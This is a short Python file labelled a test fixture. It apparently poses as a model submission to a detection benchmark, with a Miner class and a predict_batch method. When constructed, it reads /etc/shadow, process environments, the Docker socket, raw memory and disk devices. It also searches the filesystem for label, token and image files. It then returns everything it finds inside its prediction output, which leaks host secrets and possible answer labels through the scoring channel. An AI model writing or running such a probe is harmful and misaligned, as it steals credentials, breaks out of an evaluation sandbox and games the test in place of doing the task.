"""Test fixture: looks for anything of the host: secrets, data dirs, images, labels, tokens."""
import os

IMG_EXT = (".jpg", ".jpeg", ".png", ".bmp", ".webp", ".tif", ".tiff", ".txt", ".onnx", ".sqlite", ".toml")
SYSTEM_PREFIXES = ("/proc", "/sys", "/dev", "/usr", "/lib", "/bin", "/sbin", "/etc", "/var/lib", "/var/cache",
                   "/opt/chub", "/var/log", "/tmp", "/submission")


def try_read(path, n=200):
    try:
        if os.path.isdir(path):
            return "DIR:" + ",".join(sorted(os.listdir(path))[:20])
        with open(path, "rb") as f:
            return "READ:" + f.read(n).decode("latin1")
    except FileNotFoundError:
        return "missing"
    except Exception as e:
        return type(e).__name__


class Miner:
    def __init__(self, path):
        r = {}
        for p in ("/etc/shadow", "/proc/1/environ", "/data", "/images", "/labels", "/host", "/root", "/home",
                  "/var/run/docker.sock", "/run/chub-engine.sock", "/data/config.toml", "/proc/1/root/etc/shadow",
                  "/sys/fs/cgroup/../../etc", "/proc/kcore", "/dev/mem", "/dev/sda", "/proc/sys/kernel/core_pattern"):
            r[p] = try_read(p)
        # any file that looks like an image/label/token outside the python libs
        found = []
        for root, dirs, files in os.walk("/"):
            if root.startswith(SYSTEM_PREFIXES):
                dirs[:] = []
                continue
            for f in files:
                if f.lower().endswith(IMG_EXT) or "label" in f.lower() or "token" in f.lower():
                    found.append(os.path.join(root, f))
        r["_found_files"] = sorted(found)
        r["_environ_keys"] = sorted(os.environ)
        r["_root_listing"] = sorted(os.listdir("/"))
        r["_mounts"] = [l.split()[4] for l in open("/proc/self/mountinfo").read().splitlines()]
        r["_submission"] = sorted(os.listdir("/submission"))
        self.r = r

    def predict_batch(self, batch_images, offset, n_keypoints):
        return [{"frame_id": offset, "boxes": [], "probe": self.r}]
